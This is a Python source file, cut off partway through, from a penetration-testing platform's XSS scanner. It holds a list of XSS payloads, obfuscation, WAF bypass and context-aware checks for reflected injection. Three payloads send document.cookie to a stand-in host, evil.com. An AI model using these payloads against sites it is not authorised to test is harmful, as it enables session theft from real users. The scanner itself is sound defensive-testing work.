# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/web_xss_engines.py
"""web_xss_engines —— 由 web_engines.py（web_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import random
from html import unescape as _html_unescape
from urllib.parse import unquote
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import (
    build_attack_url, async_get, obfuscate_payload,
)
from vulnclaw.engines.base import (
    BaseEngine, _parse_response, is_server_output, is_likely_reflection,
    _payload_fragments, _payload_variants,
)
from vulnclaw.core.shadow_predicate import (
    RECORD_DIVERGENCE, attribute, run_shadow, shadow_enabled,
)
from typing import Dict, List, Optional, Tuple


# 完整 HTML 文档的结构指纹 —— 见 `_maybe_dom_xss` 的长度门槛说明。
_HTML_DOC_RE = re.compile(r"<!doctype\s+html|<html[\s>]", re.I)


def _looks_like_html_document(html: str) -> bool:
    """正文是否带完整 HTML 文档骨架（doctype/html）。

    用途：DOM 静态分析的长度门槛。真实的 DOM 注入页往往只有一两百字节
    （`<html><body><script>...location.hash...</script></body></html>`），
    仅凭长度判「不可能含有效 JS」会整片漏判；而孤立片段
    （一段 `<script>` 文本、纯注释）信息量确实不足，仍应跳过。
    """
    return bool(_HTML_DOC_RE.search(str(html or "")))


# ============================================================
# XSSEngine
# ============================================================
class XSSEngine(BaseEngine):
    """XSS 检测引擎"""
    name = "xss"
    description = "XSS（跨站脚本）检测引擎"

    priority_params = [
        "q", "search", "query", "s", "keyword", "name", "text",
        "comment", "message", "content", "title", "tag", "category",
        "redirect", "return", "next", "url", "link", "ref", "source",
        "input", "data", "value", "filter", "page", "view"
    ]

    payloads = [
        ("<script>alert(1)</script>", "基础script标签"),
        ("<img src=x onerror=alert(1)>", "img事件"),
        ("<svg onload=alert(1)>", "svg事件"),
        ("<body onload=alert(1)>", "body事件"),
        ("<iframe src=javascript:alert(1)>", "iframe"),
        ("<a href=javascript:alert(1)>click</a>", "a标签"),
        ("'><script>alert(1)</script>", "单引号闭合"),
        ('"><script>alert(1)</script>', "双引号闭合"),
        ("</script><script>alert(1)</script>", "提前闭合script"),
        ("';alert(1);//", "分号闭合"),
        ('";alert(1);//', "双引号分号"),
        ("'})alert(1)//", "括号闭合"),
        ("'><img src=x onerror=alert(1)>", "闭合+img"),
        ("<ScRiPt>alert(1)</ScRiPt>", "大小写script"),
        ("<IMG SRC=x OnErRoR=alert(1)>", "大小写事件"),
        ("<svg/onload=alert(1)>", "无空格绕过"),
        ("%3Cscript%3Ealert(1)%3C/script%3E", "URL编码script"),
        ("%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", "URL编码img"),
        ("&lt;script&gt;alert(1)&lt;/script&gt;", "HTML实体"),
        ("&#60;script&#62;alert(1)&#60;/script&#62;", "十进制编码"),
        ("<div onmouseover=alert(1)>hover</div>", "鼠标悬停"),
        ("<input onfocus=alert(1) autofocus>", "自动聚焦"),
        ("<details ontoggle=alert(1)>", "details事件"),
        ("<marquee onstart=alert(1)>", "marquee事件"),
        ("<video src=x onerror=alert(1)>", "video事件"),
        ("<audio src=x onerror=alert(1)>", "audio事件"),
        ("javascript:alert(1)", "javascript伪协议"),
        ("data:text/html,<script>alert(1)</script>", "data伪协议"),
        ("<script>eval('alert(1)')</script>", "eval混淆"),
        ("<script>alert`1`</script>", "模板字符串"),
        ("<script>/*alert(1)*/</script>", "多行注释"),
        ("<script>alert(1)//</script>", "注释绕过"),
        ("<script>alert(1)</script><!--", "HTML注释"),
        ("<script>document.write(1)</script>", "document.write"),
        ("<img src=x onerror=this.constructor.constructor('alert(1)')()>", "constructor绕过"),
        ("<svg/onload=this.constructor.constructor`alert(1)```>", "反引号绕过"),
        ("<img src=x onerror=alert`1`>", "模板字符串事件"),
        ("<img src=x onerror=alert(1)//", "注释+img"),
        ('" onmouseover=alert(1) "', "属性注入"),
        ("' onfocus=alert(1) autofocus", "焦点注入"),
        ('" onclick=alert(1) "', "点击注入"),
        ("<svg><script>alert(1)</script>", "svg内script"),
        ("<math><script>alert(1)</script>", "math内script"),
        ("<details/open/ontoggle=alert`1`>", "details无空格"),
        ("<video/src=1/onerror=alert`1`>", "video无空格"),
        ("<audio/src=1/onerror=alert`1`>", "audio无空格"),
        ("<marquee/onstart=alert`1`>", "marquee无空格"),
        ("<body/onload=alert`1`>", "body无空格"),
        ("<iframe/src=javascript:alert`1`>", "iframe无空格"),
        ("<a/href=javascript:alert`1`>click", "a标签无空格"),
        ("<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>", "charCode绕过"),
        ("<script>eval(atob('YWxlcnQoMSk='))</script>", "base64绕过"),
        ("<img src=x onerror=prompt(1)>", "prompt"),
        ("<img src=x onerror=confirm(1)>", "confirm"),
        ("<img src=x onerror=document.cookie>", "cookie窃取"),
        ("<img src=x onerror=fetch('http://evil.com?c='+document.cookie)>", "外带cookie"),
        ("<script>fetch('http://evil.com?c='+document.cookie)</script>", "外带cookie2"),
        ("<script>new Image().src='http://evil.com?c='+document.cookie</script>", "Image外带"),
    ]

    DOM_XSS_PATTERNS = [
        r'document\.write\s*\(',
        r'document\.writeln\s*\(',
        r'innerHTML\s*=',
        r'outerHTML\s*=',
        r'eval\s*\(',
        r'setTimeout\s*\([^,]+,\s*\d+\)',
        r'setInterval\s*\([^,]+,\s*\d+\)',
        r'location\.hash',
        r'location\.search',
        r'document\.URL',
        r'document\.documentURI',
        r'\.innerHTML\s*\+\s*=',
        r'createElement\s*\(',
        r'appendChild\s*\(',
        r'insertAdjacentHTML\s*\(',
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # url 兜底（2026-10-19）：上游（如 phases_executor._execute_engine_check 在
        # task 显式带 "target": None 时）可能把 url=None 传进来；finding['url']
        # 绝不允许为 None，否则报告层 v.get('url','') 会原样吐出 None。
        url = str(url or "").strip()
        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(url, session=session, timeout=5, no_retry=True)
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001
                return None

        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        if not await self._is_param_reflected(url, param, normal_resp, parsed_query, session):
            # 无反射 → 反射型不成立；但 **DOM 型仍可能成立**（2026-09-17 接线）。
            # 这是 `detect_dom_xss`（此前零调用点）唯一合理的触发位置：
            # 它在反射型没有结论时补一条"静态特征线索"（severity=Medium、confidence=low，
            # 明确标注需人工复核），而不是把 DOM 型 XSS 整类留成零覆盖。
            _dom = await self._maybe_dom_xss(url, param, normal_resp)
            if _dom:
                return _dom
            self.log_debug(f"参数 {param} 无反射，跳过 XSS 检测")
            return None

        if is_static:
            # 静态页保持原行为（浅测 5 条）：不引入 AI 探针，避免探针挤占本就很小的配额
            payloads = self.reorder_payloads_by_param(param)[:5]
        else:
            # P1-③：探针判上下文 → 针对性 payload 优先（检出更快更准；只重排不删除）
            ctx = await self._probe_reflection_context(url, param, parsed_query, session)
            # AI 层2 接线（2026-09-16）：AI 探针**前置**，固定 payload 列表完整保留。
            # ⚠️ 不替代固定列表 —— 探针只能提高"优先命中"概率，无法证明漏洞不存在；
            # 先用探针争取早命中早返回，未命中时仍按原列表穷举（零 FN 风险）。
            # 传入重排后的列表作为 base，保持原有"按参数名重排"语义不变。
            payloads = await self._probe_payloads(
                url,
                param,
                context_hint=f"反射上下文={ctx}",
                base_payloads=self.reorder_payloads_by_param(param),
            )
            if ctx != "body":
                payloads = self._prioritize_payloads_for_context(payloads, ctx)

        for payload, desc in payloads:
            if not is_static and self.enable_obfuscation and random.random() > 0.3:
                try:
                    mutated = obfuscate_payload(payload)
                    if mutated != payload:
                        result = await self._test_xss_payload(
                            url, param, mutated, f"{desc}(混淆)",
                            normal_resp, parsed_query, session
                        )
                        if result:
                            return result
                except Exception:  # noqa: BLE001
                    logger.debug("suppressed exception (engine audit)")

            result = await self._test_xss_payload(
                url, param, payload, desc,
                normal_resp, parsed_query, session
            )
            if result:
                return result

            if compliant:
                await asyncio.sleep(0.2)

        return None

    # 上下文 → payload 优先选择器（P1-③，2026-09-15）：命中任一子串的 payload 提前。
    # 只重排不删除 —— 判定端三层逻辑不变，零 FN 风险。
    _CTX_PAYLOAD_HINTS = {
        # script 文本区：只有逃逸型（闭合标签/语句中断）有效
        "script": ("</script", "alert(1)//", "})alert"),
        # 属性区：闭合引号 + 事件处理器
        "attr": ("onmouseover=", "onfocus=", "onclick=", "onerror=", "ontoggle=", "onstart=", "onload="),
        # 标签名位置：直接补全事件标签
        "tag": ("<svg", "<img", "<details", "<video", "<audio", "<marquee", "<body", "<iframe"),
    }

    def _prioritize_payloads_for_context(self, payloads: List[Tuple[str, str]], ctx: str) -> List[Tuple[str, str]]:
        hints = self._CTX_PAYLOAD_HINTS.get(ctx)
        if not hints or not payloads:
            return payloads
        pri, rest = [], []
        for item in payloads:
            p = str(item[0]).lower()
            (pri if any(h in p for h in hints) else rest).append(item)
        return pri + rest

    async def _probe_reflection_context(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> str:
        """一次探针请求判定反射上下文（'script'|'attr'|'tag'|'body'）。

        marker 含引号+标签形态，让反射点落进哪个区域就能被 _locate_reflection_context
        正确归类；探测失败/未回显一律回退 'body'（零回归：回退时 payload 顺序不变）。
        """
        marker = 'vz7q9m2k"><svg/x>'
        attack_url = build_attack_url(url, param, marker, parsed_query)
        try:
            resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
            _status, text, _ = await _parse_response(resp)
        except Exception:  # noqa: BLE001
            return "body"
        text = text or ""
        if 'vz7q9m2k' not in text:
            return "body"
        return self._locate_reflection_context(text, marker)

    async def _test_xss_payload(
        self,
        url: str,
        param: str,
        payload: str,
        desc: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> Optional[Dict]:
        normal_resp[1] if isinstance(normal_resp, tuple) else await normal_resp.text()
        attack_url = build_attack_url(url, param, payload, parsed_query)

        try:
            attack_resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)

            if isinstance(attack_resp, tuple):
                attack_status, attack_text = attack_resp[0], attack_resp[1]
            else:
                attack_status, attack_text = attack_resp.status, await attack_resp.text()

            # 2026-10-18：框架控制面哨兵（[REQUEST-*] / Blocked by egress/…）不是服务端
            # 输出——回显型判定必须建立在真实字节上，否则会"自证"出幻影 XSS。
            # **只收紧不放宽**：真实响应时下方 _is_xss_reflected / diff 分支行为不变。
            if not is_server_output(attack_status, attack_text):
                self.log_debug(f"非服务端响应 (status={attack_status})，跳过 payload: {payload[:30]}")
                return None

            if attack_status in (403, 406) and len(attack_text) < 100:
                self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                waf_type = "unknown"
                bypass_result = await self.try_waf_bypass(
                    url, param, payload, parsed_query, session,
                    waf_type, normal_resp
                )
                if bypass_result:
                    return bypass_result
                return None

            waf_type = await self.detect_waf(attack_text)
            if waf_type:
                self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                bypass_result = await self.try_waf_bypass(
                    url, param, payload, parsed_query, session,
                    waf_type, normal_resp
                )
                if bypass_result:
                    return bypass_result
                return None

            if self._is_xss_reflected(attack_text, payload):
                evidence = self._extract_reflected_evidence(attack_text, payload)
                result = {
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'type': f'XSS-反射型({desc})',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': evidence,
                    'diff_ratio': 0.5,
                }
                if await self._verify_xss_browser(attack_url, payload):
                    result['browser_verified'] = True
                    result['severity'] = 'Critical'
                    result['evidence'] += "；浏览器执行验证命中（弹窗/事件触发），已确认可执行"
                    result['engine_confidence'] = '极高'
                return result

            if self._has_js_execution(attack_text, payload):
                return {
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'type': f'XSS-JS执行({desc})',
                    'severity': 'Medium',
                    'engine_confidence': '中',
                    'confidence': 'medium',
                    'evidence': f"检测到JS执行特征: {self._extract_js_evidence(attack_text, payload)}",
                }

            has_diff, diff_ratio = self.has_response_diff(
                normal_resp,
                (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                threshold=0.2
            )
            if has_diff and len(attack_text) > 100:
                return {
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'type': f'XSS-疑似({desc})',
                    'severity': 'Low',
                    'engine_confidence': '低（仅长度异常）',
                    'confidence': 'low',
                    'evidence': f"响应长度异常变化 {diff_ratio:.1%}",
                    'diff_ratio': diff_ratio
                }

        except Exception as e:  # noqa: BLE001
            self.log_debug(f"XSS 检测异常 {param}: {e}")

        return None

    async def _verify_xss_browser(self, attack_url: str, payload: str = "") -> bool:
        """A1 XSS 浏览器执行验证：统一走 RenderSession（页池复用，禁冷启动），
        监听 alert/confirm/prompt 弹窗 + JS 运行时 sink 命中（P3-10）。

        弹窗命中即确认可执行；runtime 命中必须**含 payload 碎片**（与 vulnspec
        同一防误报规则——页面自身 JS 初始化调 innerHTML 不算）。渲染不可用返回
        False，不改变原"反射型"结论（安全降级）。
        """
        if not settings.xss_browser_verify:
            return False
        try:
            from vulnclaw.core.render_session import RenderSession, render_available
        except ImportError:
            return False  # 浏览器不可用，不降级原结论
        if not render_available():
            return False
        try:
            # 浏览器验证超时接 settings.xss_browser_timeout（秒→毫秒）；
            # 此前硬编码 15s，慢目标/JS 重站点真实 XSS 会被截断漏报。
            _xss_to_ms = int(settings.xss_browser_timeout or 15) * 1000
            async with RenderSession(timeout_ms=_xss_to_ms) as rs:
                if rs is None:
                    return False
                res = await rs.render_for_dialog_ex(attack_url)
        except Exception as e:  # noqa: BLE001
            self.log_debug(f"XSS 浏览器验证异常: {e}")
            return False
        if res is None:
            return False  # 渲染故障按"未确认"处理，不得当作命中
        dialog_hit, runtime_hits = res
        if dialog_hit:
            return True
        if not runtime_hits:
            return False
        # payload 碎片校验：runtime sink 的 detail 必须含 payload 核心 24 字符
        core = (payload.replace('<', '').replace('>', '')
                .replace('"', '').replace("'", '').strip()[:24])
        if not core:
            return False
        for h in runtime_hits:
            detail = str(h.get("detail", "")) if isinstance(h, dict) else str(h)
            if core in detail:
                return True
        return False

    async def _is_param_reflected(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> bool:
        test_payload = f"test_reflect_{random.randint(1000, 9999)}"
        test_url = build_attack_url(url, param, test_payload, parsed_query)

        try:
            resp = await async_get(test_url, session=session, timeout=5, no_retry=True)
            if isinstance(resp, tuple):
                text = resp[1]
            else:
                text = await resp.text()

            if test_payload in text or test_payload.replace('_', '%5F') in text or test_payload.replace('_', '&#95;') in text:
                # weak7 来源闸门（层1）：错误页/access-log 页整页回显 query 串时
                # 随机探针也会出现 —— 那不是应用反射，预筛直接判否
                # （层2 基线天然成立：探针随机，正常基线不含；层3 不适用：无 HTML 语义）。
                if isinstance(resp, tuple) and len(resp) >= 3:
                    try:
                        from vulnclaw.core.response_origin import classify_origin as _wx_origin_fn
                        _wx_origin = _wx_origin_fn(resp[0], text, resp[2])
                        if _wx_origin.source in ("edge", "generic_error"):
                            return False
                    except ImportError as _wire_err:
                        logger.error(f"❌ response_origin 接线错误（不得静默降级）: {_wire_err}")
                    except Exception as _run_err:
                        logger.debug(f"suppressed exception (response_origin 运行时异常，保守放行): {_run_err}")
                return True

            return False
        except Exception as _ref_err:  # noqa: BLE001
            # 2026-11-09：反射探针异常 fail-closed。
            # 旧实现 return True 把"没观测到反射"当成"反射已证明"，是恒真放大器：
            # 任何网络抖动 / 解析器异常都会让整条 XSS 链凭空跑起来。
            # 真反射必须靠上面的 test_payload 在真实响应字节里命中来证明。
            self.log_debug(f"反射探针异常，按未反射处理: {_ref_err}")
            return False

    def _locate_reflection_context(self, text: str, payload: str) -> str:
        """定位 payload 反射点的 HTML 上下文（P2-②，2026-09-15）。

        返回 'script'|'comment'|'attr'|'tag'|'body'。基于字符串位置的启发式
        （零解析开销，1MB 响应也 <1ms，不引入 BeautifulSoup 每请求解析成本）：
        - script:  位于 <script>...</script> 文本区内
        - comment: 位于 <!-- --> 内
        - attr:    位于某标签的属性区内（'<' 与反射点之间出现 '='）
        - tag:     位于标签名位置（<svg 之后、'>' 之前且无 '='）
        - body:    自由 HTML 区（默认）
        """
        try:
            text_lower = text.lower()
            probe = (payload or "")[:24]
            idx = text.find(probe)
            if idx < 0:
                idx = text_lower.find(probe.lower())
            if idx < 0:
                return "body"
            if text_lower.rfind("<script", 0, idx) > text_lower.rfind("</script>", 0, idx):
                return "script"
            if text.rfind("<!--", 0, idx) > text.rfind("-->", 0, idx):
                return "comment"
            lt = text.rfind("<", 0, idx)
            gt = text.rfind(">", 0, idx)
            if lt > gt and lt >= 0:
                between = text[lt:idx]
                if "=" in between:
                    return "attr"
                # '<' 后到反射点之间没有 '='：反射点位于标签名处
                # （如 <svg... 的 'svg' 处，甚至 '<' 与首字母之间）
                if re.match(r"<\s*[a-zA-Z0-9-]*$", between):
                    return "tag"
            return "body"
        except Exception:  # noqa: BLE001
            return "body"

    def _is_xss_reflected(self, text: str, payload: str) -> bool:
        """payload 锚定的结构反射判定（2026-11-08 收紧"反射即命中"）。

        层 1：payload 必须以**未被转义破坏**的形态回显。HTML 实体转义
              （&lt; &gt; &quot; &#39; &#x3c;）、JSON 反斜杠-u 转义、
              URL 编码回显 ⇒ 结构已被破坏，**不算**结构反射命中
              （testaspnet 实扫 70 条 finding 中 18 条 XSS 族假阳性即此因：
               目标把 payload 转义后回显，扫描器仍按"反射即命中"报出）。
        层 2：反射点上下文决定可执行性 —— 注释内永不执行；script 文本区内
              只有能逃出当前 JS 语法的 payload（</script> 闭合型、;alert(1)//
              语句型）才有效，HTML 标签型在字符串内是死 payload。
        层 3：payload 完全未回显时，仅接受"事件处理器=形态"（onerror=）的
              注入痕迹；裸词（alert/script/eval）不再构成命中——见
              docs/records/incidents/2026-09-08-spa-shell-keyword-false-positives.md
              （SPA 大站外壳 JS 必含这些词，故此处收紧残余面）。
        """
        clean_payload = payload.replace('<', '').replace('>', '').replace('"', '').replace("'", '')
        if len(clean_payload) < 5:
            return False

        text_lower = text.lower()

        # ---- 层 1：结构反射确认（payload 锚定；转义/编码回显不算命中）----
        state = self._payload_echo_state(text, payload)
        if state == 'neutralized':
            # 反射发生了，但结构已被转义/编码破坏 ⇒ 明确不命中（也不落到层 3）
            return False
        if state != 'structural':
            # ---- 层 3：无结构反射，仅认"事件处理器=形态" ----
            # 2026-11-04：判定体抽成 `_layer3_handler_hit`（**逐字搬运**，
            # 行为零变更），再用影子判据观察「如果要求事件处理器必须落在
            # 标签内的属性位，会少掉哪些命中」。生产的返回值仍是 hit，
            # 影子结果只落归因、不参与返回（见 core/shadow_predicate.py）。
            hit = self._layer3_handler_hit(text_lower, payload)
            self._shadow_layer3(text, payload, hit)
            return hit

        # ---- 层 2：上下文可达性（P2-②）----
        ctx = self._locate_reflection_context(text, payload)
        if ctx == "comment":
            return False  # HTML 注释内永不执行
        if ctx == "script":
            # script 文本区内：只有能逃出当前 JS/字符串语法的 payload 才有效
            p = payload.lstrip().lower()
            if p.startswith('</script') or ';' in payload or '//' in payload:
                return True
            return False  # HTML 标签型落在 script 字符串内 = 死 payload
        return True

    # ---- payload 锚定的辅助（2026-11-08）----
    _JSON_UNESCAPE_RE = re.compile(r"\\u([0-9a-fA-F]{4})")

    _GENERIC_EVIDENCE_TOKENS = (
        'alert', 'script', 'onerror', 'onload', 'onmouseover', 'onfocus',
        'ontoggle', 'onstart', 'prompt', 'confirm', 'eval', 'function',
        'document', 'innerhtml', 'outerhtml', 'javascript', 'vbscript',
        'atob', 'btoa', 'constructor', 'settimeout', 'setinterval',
        'fetch', 'cookie',
    )

    _HANDLER_TOKENS = (
        'onerror=', 'onload=', 'onmouseover=', 'onfocus=', 'ontoggle=',
    )

    _JS_EXEC_TOKENS = (
        'alert(', 'confirm(', 'prompt(', 'eval(', 'document.write',
        'document.cookie', 'constructor.constructor', 'settimeout(',
        'setinterval(', 'atob(', 'btoa(', 'fetch(', '<script', '</script',
        'onerror=', 'onload=', 'onclick=', 'onmouseover=', 'onfocus=',
        'ontoggle=', 'onstart=', 'javascript:', 'vbscript:',
        'data:text/html', '.innerhtml=', '.outerhtml=', 'window.location',
    )

    @staticmethod
    def _decode_payload_intent(payload: str) -> str:
        """payload 的"危险意图"形态：percent / HTML 实体解码后的形态。

        payload 自身就是编码形态时（%3Cscript%3E… / &lt;script&gt;…），目标
        原样回显浏览器并不会执行 —— 只有解码后的形态才代表可执行结构。
        """
        raw = str(payload or "")
        if not raw:
            return ""
        intent = raw
        if '%' in intent:
            try:
                unq = unquote(intent)
            except Exception:  # noqa: BLE001
                unq = intent
            if unq != intent and any(c in unq for c in '<>"\'='):
                intent = unq
        if '&' in intent:
            try:
                unesc = _html_unescape(intent)
            except Exception:  # noqa: BLE001
                unesc = intent
            if unesc != intent and any(c in unesc for c in '<>"\'='):
                intent = unesc
        return intent

    @staticmethod
    def _payload_core(intent: str) -> str:
        """意图形态里的"结构核心"：第一个 '<' 到最后一个 '>' 之间的片段。

        前缀闭合符（' / "）只是打断属性的辅助，真正的可执行结构是标签本身；
        反射判定与证据都以核心为准，避免"只逃了引号就算命中"。
        """
        s = str(intent or "")
        i = s.find('<')
        j = s.rfind('>')
        if i >= 0 and j > i:
            return s[i:j + 1]
        return ""

    @classmethod
    def _decoded_text_forms(cls, text: str) -> List[str]:
        """响应文本的解码形态集合（HTML 实体 / JSON 反斜杠-u / URL percent）。"""
        body = str(text or "")
        forms: List[str] = []
        candidates = [
            body,
            _html_unescape(body),
            cls._JSON_UNESCAPE_RE.sub(lambda m: chr(int(m.group(1), 16)), body),
            unquote(body),
            _html_unescape(unquote(body)),
            unquote(_html_unescape(body)),
        ]
        for form in candidates:
            if form and form not in forms:
                forms.append(form)
        return forms

    def _payload_echo_state(self, text: str, payload: str) -> str:
        """payload 在响应里的回显形态：'structural' | 'neutralized' | 'none'。

        - structural : 意图形态（或结构核心）以**未转义**的原文出现 ⇒ 可执行；
        - neutralized: 只在转义/编码形态里出现（HTML 实体 / JSON 反斜杠-u /
          percent 编码）⇒ 结构已被破坏，**不**构成反射型命中（假阳性主因）；
        - none       : 完全没有回显（走层 3 的事件处理器形态兜底）。
        """
        body = str(text or "")
        intent = self._decode_payload_intent(payload)
        core = self._payload_core(intent)
        probe = core or intent
        if not probe:
            return 'none'
        probe_l = probe.lower()
        intent_l = intent.lower()
        if probe_l in body.lower():
            return 'structural'
        for form in self._decoded_text_forms(body):
            form_l = form.lower()
            if probe_l in form_l:
                return 'neutralized'
            if intent_l and intent_l in form_l:
                return 'neutralized'
        return 'none'
    def _layer3_handler_hit(self, text_lower: str, payload: str) -> bool:
        """层 3 判定体：payload 未回显时，仅认"事件处理器=形态"。

        **逐字搬运自 2026-09-15 的内联循环**（见 `_is_xss_reflected` 的 docstring
        与 `docs/records/incidents/2026-09-08-spa-shell-keyword-false-positives.md`）。
        抽成函数的唯一理由是让影子判据有一个可观测、可回滚的接缝：观察代码挂在
        调用点，判定体本身不动。改这里的任何字符都属于判据变更，必须走
        `scripts/predicate_mutation.py` + benchmark 差分。
        """
        payload_lower = payload.lower()
        for word in ('onerror', 'onload', 'onmouseover', 'onfocus', 'ontoggle'):
            if word in payload_lower and (word + '=') in text_lower:
                return True
        return False

    def _shadow_layer3(self, text: str, payload: str, primary: bool) -> None:
        """影子观察（**返回值丢弃，绝不影响本方法的调用方**）。

        候选判据：事件处理器不仅要出现在正文里，还要落在 HTML 标签的属性位
        （`<` 之后、`>` 之前）。理由——`<p>onerror=alert(1)</p>` 这种文本节点里
        的 `onerror=` 不会执行，但当前层 3 会判命中。这是**候选**判据，是否采纳
        由离线聚合 + benchmark 差分决定，生产值不变。
        """
        if not shadow_enabled():
            return
        try:
            result = run_shadow(
                "web_xss._is_xss_reflected.layer3_handler_in_tag",
                primary,
                lambda: any(
                    w in payload.lower()
                    and _handler_in_tag_position(text.lower(), w)
                    for w in ('onerror', 'onload', 'onmouseover', 'onfocus', 'ontoggle')
                ),
            )
            attribute(
                result,
                inputs={"text": text, "payload": payload},
                reason="层 3：事件处理器=形态 vs 事件处理器需落在标签属性位",
                extra={"engine": "xss", "stage": "layer3"},
                sampling=RECORD_DIVERGENCE,
            )
        except Exception:  # noqa: BLE001 - 观察者永远不能拖垮判定
            return

    def _extract_reflected_evidence(self, text: str, payload: str) -> str:
        """证据必须定位到**本次 payload**（或其变体片段）——裸词不算证据。

        旧行为：响应里出现 alert / script / onerror 等通用词就截一段当证据
        （响应里有 script 但没有本次 payload 也照样当证据）。
        新行为：① payload 原文 / 解码意图 / 结构核心；② payload 自带的事件
        处理器形态；③ 片段级回显（用共享工具确认确实回显了 payload）——三者
        都定位不到就明说"未定位到"，绝不拿裸词凑证据。
        """
        ctx = self._locate_reflection_context(text, payload)
        prefix = f"[context={ctx}] "
        body = str(text or "")
        body_l = body.lower()

        intent = self._decode_payload_intent(payload)
        core = self._payload_core(intent)
        forms: List[str] = []
        for form in [payload, intent, core] + list(_payload_variants(payload)):
            f = str(form or "")
            if len(f) >= 3 and f not in forms:
                forms.append(f)
        for form in forms:
            idx = body_l.find(form.lower())
            if idx >= 0:
                return prefix + self._evidence_snippet(body, idx, len(form))

        # payload 自带的事件处理器形态（层 3 同源）
        payload_lower = str(payload or "").lower()
        for word in ('onerror', 'onload', 'onmouseover', 'onfocus', 'ontoggle'):
            if word in payload_lower:
                idx = body_l.find(word + '=')
                if idx >= 0:
                    return prefix + self._evidence_snippet(body, idx, len(word) + 1)

        # 片段级回显：共享工具确认"确实回显了 payload"，再取最长的非通用片段
        if is_likely_reflection(body, payload):
            best = ""
            for frag in _payload_fragments(payload, 6):
                fl = str(frag or "").lower()
                if fl in body_l and fl not in self._GENERIC_EVIDENCE_TOKENS and len(fl) > len(best):
                    best = fl
            if best:
                idx = body_l.find(best)
                return prefix + self._evidence_snippet(body, idx, len(best))

        return prefix + "未在响应中定位到本次payload片段"

    @staticmethod
    def _evidence_snippet(text: str, idx: int, length: int, pad: int = 20) -> str:
        """证据片段：命中位置前后各取一点上下文。"""
        start = max(0, idx - pad)
        end = min(len(text), idx + length + pad)
        return text[start:end]
    def _has_js_execution(self, text: str, payload: str = "") -> bool:
        """JS 执行特征必须与**本次 payload** 锚定。

        旧行为：对任意响应里的通用词（onerror= / javascript: / <script> …）
        直接判 True —— 目标页面模板自带这些词时，每个参数都会报一条 JS 执行。
        新行为：① payload 必须以未被转义破坏的形态回显；② 回显里必须出现
        **本次 payload 自带**的可执行结构（token 来自 payload，不是通用词表）。
        """
        payload = str(payload or "")
        if not payload:
            return False
        body_l = str(text or "").lower()
        payload_l = payload.lower()
        state = self._payload_echo_state(text, payload)
        if state == 'neutralized':
            # 结构已被转义/编码破坏 ⇒ 响应里没有"可执行"的回显结构
            return False
        if state == 'structural':
            # payload 整体回显：要求**本次 payload 自带**的可执行结构同时出现
            # 在 payload 与响应里（不是响应里的任意通用词）
            for token in self._JS_EXEC_TOKENS:
                if token in payload_l and token in body_l:
                    return True
            return False
        # state == 'none'：payload 未整体回显，但事件处理器形态可能被单独回显
        # （与层 3 同源）。要求响应里是**未转义**的属性原文形态
        # （onerror&#x3d; 不算）。
        for token in self._HANDLER_TOKENS:
            if token in payload_l and token in body_l:
                return True
        return False
    def _extract_js_evidence(self, text: str, payload: str = "") -> str:
        """JS 执行证据片段：优先取 payload 回显附近，其次通用词兜底。"""
        body = str(text or "")
        body_l = body.lower()
        if payload:
            intent = self._decode_payload_intent(payload)
            core = self._payload_core(intent)
            for form in (payload, intent, core):
                f = str(form or "")
                if len(f) >= 3:
                    idx = body_l.find(f.lower())
                    if idx >= 0:
                        return self._evidence_snippet(body, idx, len(f))
        patterns = ['alert', 'confirm', 'prompt', 'eval', 'function', 'document.write', 'innerhtml']
        for p in patterns:
            if p in body_l:
                idx = body_l.find(p)
                if idx != -1:
                    start = max(0, idx - 20)
                    end = min(len(body), idx + 50)
                    return body[start:end]
        return "检测到JS执行特征"
    async def _maybe_dom_xss(self, url: str, param: str, normal_resp) -> Optional[Dict]:
        url = str(url or "").strip()
        """DOM 型 XSS 的**静态特征**探测（接线，2026-09-17）。

        背景：`detect_dom_xss` 早已实现（静态提取 `<script>`/事件处理器/`javascript:`
        → 匹配 `DOM_XSS_PATTERNS` + 危险函数 + 用户输入流），但**全项目零调用点**
        —— 属"已实现但悬空"的能力，DOM 型 XSS 长期零覆盖。

        接线策略（三条保守约束）：
        ① 只在**反射型未命中之后**尝试：有真反射的结论更强，不必再叠加静态特征；
        ② **同一 URL 只分析一次**（`_dom_checked` 缓存）：一个页面 N 个参数的静态特征
           结论完全相同，重复分析纯浪费；
        ③ **严重度压到 Medium 且 confidence=low**：静态匹配无法区分"危险 sink 确实
           接了外部输入"与"代码里恰好有个 eval"——真正的实锤要靠浏览器验证
           （`_verify_xss_browser`，但它需要具体 payload 触发），故这里只作线索上报。
        """
        try:
            if not settings.xss_dom_static_scan:
